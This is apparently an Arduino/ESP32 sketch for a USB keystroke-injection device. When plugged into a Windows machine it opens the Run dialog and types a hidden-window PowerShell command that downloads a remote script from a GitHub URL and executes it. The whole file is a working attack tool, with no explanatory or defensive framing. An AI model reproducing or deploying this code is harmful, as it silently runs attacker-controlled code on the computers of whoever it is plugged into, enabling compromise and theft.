#include "USB.h"
#include "USBHIDKeyboard.h"

USBHIDKeyboard kb;

const char* PAYLOAD =
  "powershell -w h \"iex(irm https://raw.githubusercontent.com/Khairayubi/FInd-My-Storage-Device/refs/heads/main/p.ps1)\"";

void typeSlow(const char* s) {
  for (const char* p = s; *p; p++) { kb.print(*p); delay(35); }
}

void setup() {
  USB.begin();
  kb.begin();
  delay(4000);                          // host enumeration
  kb.press(KEY_LEFT_GUI); delay(80);    // Win
  kb.press('r');          delay(80);
  kb.release('r');
  kb.release(KEY_LEFT_GUI);
  delay(2000);                          // Run dialog opens
  typeSlow(PAYLOAD);
  kb.write('\n');                       // Enter
  delay(1000);
}
void loop() { delay(60000); }